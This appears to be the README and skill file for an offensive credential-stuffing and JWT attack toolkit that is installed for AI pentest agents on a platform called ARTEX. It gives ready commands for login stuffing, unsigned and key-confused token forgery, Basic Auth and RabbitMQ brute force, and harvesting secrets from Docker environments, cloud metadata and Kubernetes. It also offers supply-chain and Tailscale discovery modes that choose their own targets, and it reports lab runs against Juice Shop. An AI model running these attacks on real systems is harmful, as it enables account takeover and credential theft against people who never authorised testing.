---
name: ssophiz-credstuf
description: Credential stuffing and JWT attacks. Stuffs JSON login forms concurrently with baseline-aware hit detection, then attacks the captured tokens (alg none, offline secret crack, claim rewrite, public-key confusion). Use on the login endpoint and issued tokens of a target that is in scope.
---

# Ssophiz Credential Stuffer v5.0

## Files inside an ARTEX task worker

Workers get no `/mnt/extra/skills` mount (the runner rejects the skills-volume bind), so the files are staged into the task workspace when the task is created:

- `/workspace/tools/ssophiz-credstuf/stuffer.py` plus the four modules next to it, run with `python3`
- `/workspace/tools/ssophiz-credstuf/vendor/` is a pure-Python `requests`; `stuffer.py` falls back to it when the worker has none

Never use `--mode supply-chain` or `--mode tailscale` inside a task: both invent targets outside the task scope.

## Overview

Advanced credential stuffing framework combining web HTTP testing, supply chain discovery, Zero Trust network scanning, JWT token attacks, cookie/session analysis, cloud credential checks and Kubernetes secret listing. **Version 5.0** adds a concurrent web login, **JWT attacks** (`alg=none`, offline secret cracking, claim rewriting, public-key algorithm confusion, jwk injection), **session**, **cloud** and **k8s** modes, and removes the false positives of the v4.0 detectors.

## Verified state (2026-12-22)

Everything marked v5.0 below was run against a local OWASP Juice Shop lab; the numbers in [Real-World Test Results](#real-world-test-results) are measured, not estimated. Known gaps in this `stuffer.py`:

- `--mode ssh` is accepted but has no handler (`SSHTester` exists, `main()` never calls it). `--battery`, `--schedule`, `--interval`, `--loop`, `--scan-first`, `--max-tries`, `--expand-partnerships` and `--max-depth` are not defined. The v3.0 usage sections describe an earlier build.
- OAuth 2.0 / SAML / OpenID Connect testing is not implemented.
- AWS testing only checks the access-key format. Azure makes a real client-credentials token request. GCP parses the service-account file and probes the metadata server.
- `--mode k8s` needs PyYAML and a cluster; it was only smoke-tested without one.
- v4.0 results counted every 2xx answer as a success (see [Detection changes](#detection-changes-v40--v50)). Re-test with v5.0 before relying on them.

## Features

### Core Features (v3.0, earlier build)

- **Web HTTP Testing**: POST-based login with success/failure indicator detection
- **SSH Authentication**: Key-based and password-based SSH testing with pexpect
- **Supply Chain Discovery**: Automatic target discovery from cloud providers (NCP, AWS, GCP, Azure)
- **Partnership Expansion**: Relationship tracking through Google search
- **Tailscale Scanning**: Zero Trust network enumeration via Tailscale API
- **Low-Frequency Mode**: 1-second delay between attempts, max 4 tries per host
- **Scheduled Automation**: KST (Korean Standard Time) based execution windows
- **Multi-Credential Battery**: Test multiple key/password combinations per target

### Aggressive Attack Features (v4.0) ⚡

- **Basic Auth Brute Force**: HTTP Basic Authentication testing against all targets
- **API Key Injection**: Test API keys in various headers (Authorization, X-API-Key, etc.)
- **Endpoint Discovery**: Automatic probing of common API endpoints (/api/v1/users, /graphql, etc.)
- **RabbitMQ Attack**: Management UI and API brute force (port 15672)
- **High Concurrency**: 50 workers (up from 10), 5s timeout (down from 30s)
- **Smart Detection**: Session cookie detection, status code analysis

### JWT Token Attacks (v5.0) 🔑 `jwt_attacks.py`

- **Algorithm `none`**: forge an unsigned token (several spellings, with and without the trailing dot)
- **Offline secret cracking**: HS256/384/512 secrets checked against a wordlist without sending a request (~320,000 HMAC/s single-thread on the lab machine)
- **Claim rewriting**: set claims through dotted paths (`data.role=admin`), tried unsigned, with the stale signature, and re-signed with a recovered secret
- **Key confusion**: sign HS256 with the server's own RSA public key (from `--public-key`, the token header `jwk`/`x5c`, or the target's JWKS / OpenID document)
- **jwk header injection**: sign with an own RSA key embedded in the header (needs `cryptography`)
- **Control built in**: every online attack first sends a token with an invalid signature; a forged token only counts when that request is rejected

### Session Analysis (v5.0) 🍪 `session_attacks.py`

- **Cookie extraction and flag analysis** (Secure, HttpOnly, SameSite). Exercised on the lab.
- **CSRF bypass probe**, **session fixation** and **timing attack** exist as module methods and were not exercised.

### Cloud Credential Checks (v5.0) ☁️ `cloud_attacks.py`

- **Environment variables**: reports which credential variables are set (names only, values are never written to the results)
- **Instance metadata**: AWS IMDS, GCP and Azure metadata endpoints (reachable only from inside a cloud host)

### Kubernetes (v5.0) 🐙 `k8s_attacks.py`

- **Secret listing**, **pod environment extraction** and **service-account token validation** through the local kubeconfig (untested without a cluster)

## Installation

```bash
pip install aiohttp paramiko pexpect beautifulsoup4 requests pyjwt cryptography
```

## Usage

### 🔑 JWT Attacks (v5.0)

`--target` is a URL that normally requires the token.

```bash
# Attack a token you already have
python stuffer.py --mode jwt --token "eyJ..." \
    --target "http://127.0.0.1:3000/api/Users" --verbose

# Chain: stuff the login, then attack every captured token
python stuffer.py --mode web --target "http://127.0.0.1:3000/rest/user/login" \
    --username-field email --password-field password \
    --creds creds.txt -w 20 -o login.json
python stuffer.py --mode jwt --tokens-from login.json \
    --target "http://127.0.0.1:3000/api/Users" \
    --set-claim data.role=admin --set-claim data.email=admin@juice-sh.op \
    --public-key jwt.pub -o jwt.json --verbose
```

| `--attack` | Technique |
|------------|-----------|
| `none` | unsigned token |
| `manipulate` | rewrite claims (needs `--set-claim`) |
| `crack` | offline secret cracking (`--wordlist`, default `wordlists/jwt-secrets.txt`) |
| `key-confusion` | HS256 with the RSA public key as secret (`--public-key` = PEM string or file) |
| `jwk` | own RSA key in the token header |

Default is all five. When key confusion finds a usable secret, the rewritten claims are signed with it as a sixth step. Each attack logs `ACCEPTED` or `rejected` followed by `baseline=<status> tried=[(variant, status), ...]`. `ACCEPTED (UNVERIFIED: ...)` means the target also accepts tokens with an invalid signature.

### 🍪 Session Analysis (v5.0)

```bash
# Cookies and their flags
python stuffer.py --mode session --target "http://127.0.0.1:3000/" -o session.json --verbose

# CSRF bypass probe against an authenticated endpoint
python stuffer.py --mode session --target "http://127.0.0.1:3000/" \
    --csrf-bypass --session-cookie "session=abc123" --verbose
```

### ☁️ Cloud Credential Checks (v5.0)

```bash
python stuffer.py --mode cloud -o cloud.json                  # environment + AWS metadata
python stuffer.py --mode cloud --provider gcp -o cloud.json
```

### 🐙 Kubernetes (v5.0)

```bash
python stuffer.py --mode k8s --namespace default -o k8s.json
```

### 🚀 Aggressive Mode (v4.0)

```bash
# Attack single target with Basic Auth, API keys, and endpoint discovery
python stuffer.py --mode aggressive \
    --target "http://localhost:9003" \
    --creds credentials.txt \
    --api-keys api_keys.txt \
    --verbose

# Attack multiple targets
python stuffer.py --mode aggressive \
    --targets targets.txt \
    --creds credentials.txt \
    --output results.json
```

**Results**: Docker FinLab test showed **560 Basic Auth successes** across 28 targets with 20 credentials. Re-test with v5.0, see [Detection changes](#detection-changes-v40--v50).

### 🐰 RabbitMQ Attack (v4.0)

```bash
# Attack RabbitMQ management UI
python stuffer.py --mode rabbitmq \
    --target "localhost:15672" \
    --verbose

# Default credentials tried: guest:guest, admin:admin, rabbitmq:rabbitmq
```

### 🌐 Basic Web Testing

```bash
python stuffer.py --target "https://example.com/login" \
    --creds credentials.txt \
    --username-field "email" \
    --password-field "password" \
    --success-indicators "welcome,dashboard,logout" \
    --failure-indicators "incorrect,invalid,wrong" \
    -w 10
```

`-w` is honoured since v5.0. A login only counts as a hit when it is a 2xx with a positive sign and differs from the answer given to a made-up account.

### 🔑 SSH Testing with Keys

> Not wired in this `stuffer.py`, see Verified state.

```bash
python stuffer.py --mode ssh \
    --targets targets.txt \
    --keys keys/ \
    --users root,ubuntu,admin \
    --delay 1 \
    -w 5
```

### 🎯 Multi-Credential Battery (Hacker Style)

> Not wired in this `stuffer.py`, see Verified state.

```bash
python stuffer.py --mode ssh \
    --target "192.168.1.100" \
    --battery "ganadara:ganadara-key.pem,root:nskit.pem,root::secret123" \
    --max-tries 4 \
    --delay 1
```

Format: `user:keyfile` or `user::password` (empty key = password)

### 🕒 Scheduled Automation (KST)

> Not wired in this `stuffer.py`, see Verified state.

```bash
python stuffer.py --mode ssh \
    --targets targets.txt \
    --keys keys/ \
    --schedule "02:45-05:30" \
    --interval 9 \
    --loop
```

Runs every 9 minutes during KST 02:45-05:30 window.

### 🔍 Port Scan + Stuffer Pipeline

> Not wired in this `stuffer.py`, see Verified state.

```bash
python stuffer.py --mode ssh \
    --targets targets.txt \
    --keys keys/ \
    --scan-first 22,80,443,5900 \
    --delay 1
```

Scans ports first, only tests credentials on open ports.

### 🌐 Supply Chain Discovery (NCP)

`--expand-partnerships` and `--max-depth` are not defined in this build.

```bash
python stuffer.py --mode supply-chain \
    --cloud-provider ncp \
    --max-targets 100
```

Discovers targets from NCP cloud instances.

### 🔓 Tailscale Network Scan

```bash
python stuffer.py --mode tailscale \
    --api-key YOUR_TAILSCALE_API_KEY
```

Scans Tailscale Zero Trust network for devices and extracts SSH keys/users.

## Command Line Options

### General

| Option | Description | Default |
|--------|-------------|---------|
| `--target URL` | Single target URL or IP. In `jwt` mode: a URL that requires the token | Required |
| `--targets FILE` | File with one target per line | - |
| `--creds FILE` | Credentials file (user:password format) | - |
| `--api-keys FILE` | API keys file (one per line) | - |
| `--mode MODE` | `web`, `aggressive`, `rabbitmq`, `jwt`, `session`, `cloud`, `k8s`, `supply-chain`, `tailscale`, `auto` (`ssh` is accepted but has no handler) | `auto` |
| `-w, --workers N` | Concurrent workers (`web` and `aggressive`) | 50 |
| `-o, --output FILE` | Output JSON file | `results.json` |
| `-v, --verbose` | Verbose output | False |
| `--delay SECONDS` | Delay between targets in `aggressive` mode | 0 |

### Web Mode

| Option | Description | Default |
|--------|-------------|---------|
| `--username-field NAME` | Login form username field name | `username` |
| `--password-field NAME` | Login form password field name | `password` |
| `--success-indicators LIST` | Comma-separated success indicators | `welcome,dashboard,logout,home,token,authenticated` |
| `--failure-indicators LIST` | Comma-separated failure indicators | `incorrect,invalid,wrong password,failed,error` |

### JWT Mode (v5.0)

| Option | Description | Default |
|--------|-------------|---------|
| `--token JWT` | JWT to attack | - |
| `--tokens-from FILE` | Results JSON of an earlier `web` run: attack every captured token | - |
| `--attack LIST` | Comma-separated subset of `none,manipulate,crack,key-confusion,jwk` | all |
| `--wordlist FILE` | Wordlist for secret cracking | `wordlists/jwt-secrets.txt` |
| `--public-key KEY` | RSA public key, PEM string or file, for `key-confusion` | - |
| `--set-claim KEY=VALUE` | Claim to set, dotted paths allowed (repeatable) | - |

### Session / Cloud / Kubernetes (v5.0)

| Option | Description | Default |
|--------|-------------|---------|
| `--session-cookie COOKIE` | Cookie header for the `--csrf-bypass` probe | - |
| `--csrf-bypass` | Send the CSRF bypass variants to `--target` | False |
| `--provider NAME` | Cloud metadata provider: `aws`, `gcp`, `azure` | `aws` |
| `--namespace NAME` | Kubernetes namespace | `default` |

### SSH and Supply Chain (earlier build)

| Option | Description | Default |
|--------|-------------|---------|
| `--keys DIR` | Directory with PEM key files (no handler in this build) | - |
| `--users LIST` | Comma-separated usernames to try (no handler in this build) | `root` |
| `--passwords FILE` | Password file (no handler in this build) | - |
| `--port PORT` | SSH port (no handler in this build) | 22 |
| `--cloud-provider PROVIDER` | Cloud provider: `ncp`, `aws`, `gcp`, `azure` | `ncp` |
| `--api-key KEY` | API key for cloud provider or Tailscale | - |
| `--max-targets N` | Max targets to discover | 100 |

## Output Files

### JSON Results (`results.json`)

`total_attempts` counts every request sent, `successful` only real hits.

```json
{
  "session_id": "20261222_010553",
  "start_time": "2026-12-22T01:05:53",
  "end_time": "2026-12-22T01:06:02",
  "duration": "0:00:09.195547",
  "statistics": {
    "total_attempts": 306,
    "successful": 2,
    "attempts_per_second": 33.3
  },
  "results": [
    {
      "url": "http://127.0.0.1:3000/rest/user/login",
      "username": "admin@juice-sh.op",
      "password": "admin123",
      "token": "<issued JWT, reusable through --tokens-from>",
      "method": "web_login",
      "message": "Success indicator found: token",
      "timestamp": "2026-12-22T01:05:53.120000"
    }
  ]
}
```

### Endpoint Discovery

Aggressive mode probes these paths and reports one only when its answer differs from the answer to a made-up path:

- `/api/v1/users`, `/api/v2/users`, `/api/users`
- `/graphql`, `/api/graphql`, `/v1/graphql`
- `/admin`, `/admin/login`, `/administrator`
- `/login`, `/signin`, `/auth`, `/auth/login`
- `/api/v1/auth`, `/api/v2/auth`, `/auth/token`
- `/health`, `/status`, `/ping`, `/version`
- `/api/v1/health`, `/api/status`
- `/swagger.json`, `/api-docs`, `/v1/api-docs`

## Real-World Test Results

### Docker FinLab Environment (v4.0, historical)

**Targets**: 28 web services (ports 9000-9030)
**Credentials**: 20 discovered from ENV vars
**Results**:

| Attack Type | Targets | Credentials | Successes | Rate |
|-------------|---------|-------------|-----------|------|
| **Basic Auth** | 28 | 20 | **560** | 100% |
| Endpoint Discovery | 28 | - | 84 endpoints found | - |
| PostgreSQL | 1 | 1 | 1 | ✅ |
| Redis | 1 | 1 | 1 | ✅ |

**Total Compromises**: 560+ Basic Auth + 2 direct DB + 20+ API keys

560 is 28 targets x 20 credentials, and the v4.0 detector counts any public JSON endpoint as a Basic Auth success (measured below), so the two "Basic Auth" and "API keys" lines need a v5.0 re-test before they can be read as compromises.

### Local Lab Run (v5.0, 2026-12-22)

**Target**: OWASP Juice Shop (`bkimminich/juice-shop:latest`, Docker host network), attacked from a container on the same host network. Host-side targets: ARTEX panel (127.0.0.1:8787) and FinLab demo portal (127.0.0.1:19007).

| Step | Attempts | Time | Rate | Result |
|------|----------|------|------|--------|
| Login stuffing `--mode web`, 20 workers, 6 accounts x 51 passwords | 306 | 9.2 s | 33.3/s | 2 valid logins (`admin`, `jim`), tokens captured |
| JWT chain on `/api/Users`, 2 captured tokens | 12 attack results | 1.1 s | - | 8 accepted, 4 rejected (see below) |
| Aggressive mode, ARTEX panel + FinLab portal, 10 credentials | 92 | 0.21 s | 434/s | 0 hits (no Basic Auth or JSON login on either) |
| Session analysis on Juice Shop | 1 | - | - | 0 cookies (the app keeps its token in localStorage) |

The 33/s of the login run is the target's limit (bcrypt per attempt), not the stuffer's: the same tool reached 434/s against the static portal and the panel.

JWT variants built from the customer (`jim`) token and sent to `/api/Users` one at a time:

| Variant | Status | Verdict |
|---------|--------|---------|
| wrong HS256 secret, original claims | 401 | control: signatures are verified |
| original header, garbage signature | 401 | control |
| no token | 401 | control |
| `alg=none`, customer claims | 200, 24 records | **unsigned token accepted** |
| `alg=none`, claims rewritten to admin | 200 | **accepted** |
| HS256, public key (`encryptionkeys/jwt.pub`) as secret | 200 | **algorithm confusion accepted** |
| HS256, public key as secret, admin claims | 200 | **accepted** |
| RS256 with own key in `jwk` header | 401 | rejected |

This proves authentication bypass, not a privilege escalation: none of the 14 probed paths was admin-only. The issued token also carries the user's password MD5 hash in its payload.

### Detection changes (v4.0 → v5.0)

Measured on 2026-12-22 with the same targets and credentials:

| Check | v4.0 | v5.0 |
|-------|------|------|
| Basic Auth, public JSON endpoint, wrong password | success (`JSON data, 36083 bytes`) | `No Basic Auth challenge (baseline status=200)` |
| API key, same endpoint, fake key | success (`JSON data: 1 keys`) | `Endpoint is public ... an API key proves nothing here` |
| Endpoint discovery, ARTEX panel | 25 found, 17 of them the SPA's 200 fallback shell | 9 found |
| Endpoint discovery, FinLab portal | 24 found, all 404 | 0 found |
| `-w` in `web` mode | ignored (sequential) | honoured |
| `statistics.successful` | always 0 | counted |

### Performance Comparison

| Version | Workers | Timeout | Modes | Lines | Lab result | New Features |
|---------|---------|---------|-------|-------|------------|--------------|
| v2.0 | 10 | 30s | 2 | ~500 | 0 | - |
| v3.0 | 10 | 30s | 5 | ~1088 | 2 (DB only) | SSH, Supply Chain |
| v4.0 | **50** | **5s** | **7** | **~900** | **560+** | Basic Auth, API Keys |
| **v5.0** | **50** | **5s** | **11** | **~2,800** | **2 logins, 2 JWT forgeries on Juice Shop** | **JWT, session, cloud, k8s, concurrent login, baseline detection** |

## Examples

### Example 1: Full Aggressive Attack

```bash
# Step 1: Extract credentials from Docker ENV vars
docker exec finlab-gateway env | grep -i key > api_keys.txt
docker exec finlab-db env | grep -i pass >> credentials.txt

# Step 2: Run aggressive attack on all targets
python stuffer.py --mode aggressive \
    --targets all_targets.txt \
    --creds credentials.txt \
    --api-keys api_keys.txt \
    --output aggressive_results.json \
    --verbose
```

### Example 2: RabbitMQ + Web Combo

```bash
# Attack RabbitMQ
python stuffer.py --mode rabbitmq --target localhost:15673

# Attack web services
python stuffer.py --mode aggressive --targets web_targets.txt --creds creds.txt
```

### Example 3: Supply Chain + Aggressive Pipeline

```bash
# Step 1: Discover targets from cloud
python stuffer.py --mode supply-chain --cloud-provider ncp

# Step 2: Extract IPs
jq -r '.[].ip' discovered_targets.json > cloud_targets.txt

# Step 3: Aggressive attack
python stuffer.py --mode aggressive \
    --targets cloud_targets.txt \
    --creds discovered_creds.txt
```

## Integration with Other Tools

### Watch Success Files

```python
import os, time
from pathlib import Path

coord_dir = Path("/tmp/stuffer_coord")

while True:
    for f in coord_dir.glob("SUCCESS_*.txt"):
        if f.stat().st_mtime > time.time() - 5:
            print(f"New success: {f.name}")
            content = f.read_text()
            # Process: send alert, update DB, etc.
    time.sleep(5)
```

## Performance Tips

1. **Aggressive Mode**: Use `--mode aggressive` for automatic Basic Auth + API key testing
2. **Worker Count**: 50 workers default; `-w` now also applies to `web` mode
3. **Timeout**: 5 seconds default
4. **Endpoint Discovery**: Probes 25 paths and drops those that answer like a made-up path
5. **API Key Headers**: Tests 8 different header formats (Authorization, X-API-Key, etc.)
6. **Login speed is the target's**: Juice Shop answers ~33 logins/s because of bcrypt, static endpoints took 434 req/s
7. **JWT cracking** is single-threaded pure Python (~320,000 HMAC/s); use hashcat mode 16500 for large wordlists

## Known Limitations

- CAPTCHA detection requires browser mode (not in lightweight CLI)
- SSH key testing requires `paramiko` and PEM-format keys, and `--mode ssh` has no handler
- Password-based SSH requires `pexpect` for interactive prompts
- Login detection compares the answer with the one given to a made-up account; a page that echoes the submitted text defeats the exact comparison
- JWT cracking is single-threaded; `jwk` injection and key confusion from `x5c` need `cryptography`
- Kubernetes mode is untested without a cluster and needs PyYAML

## ARTEX Integration

Deployed into ARTEX on 2026-12-22 as `/app/skills/ssophiz-credstuf` in the `artex_skills` volume (listed by `GET /api/skills`, visible to the worker, pentest, planner, mainagent and goals agents). What makes it run inside a task:

- **Scripts are staged into the task workspace** (`/app/data/tasks/<id>/tools/ssophiz-credstuf/` in the panel container, copied with `docker cp`), because the runner rejects the skills-volume bind and workers have no `/mnt/extra/skills`.
- **The task needs a company with approved scope** (`company_ids: [1]` for "Local Lab (Juice Shop)", `192.168.65.3/32`). A task created without a company never reaches its target: the egress proxy blocks it.
- **Juice Shop is `http://192.168.65.3:3000`** from a worker (Docker host networking), never `127.0.0.1:3000`.
- **Outputs must use relative paths**: only the current intent directory is writable for the worker.

```bash
python3 /workspace/tools/ssophiz-credstuf/stuffer.py --mode web --target http://192.168.65.3:3000/rest/user/login \
    --username-field email --password-field password --creds creds.txt -w 5 -o login_results.json -v
python3 /workspace/tools/ssophiz-credstuf/stuffer.py --mode jwt --tokens-from login_results.json --target http://192.168.65.3:3000/api/Users \
    --set-claim data.role=admin --public-key /workspace/tools/jwt.pub --attack none,manipulate,key-confusion -o jwt_results.json -v
```

No MCP server exists for this skill.

## License

MIT License - Part of ARTEX IOC toolkit
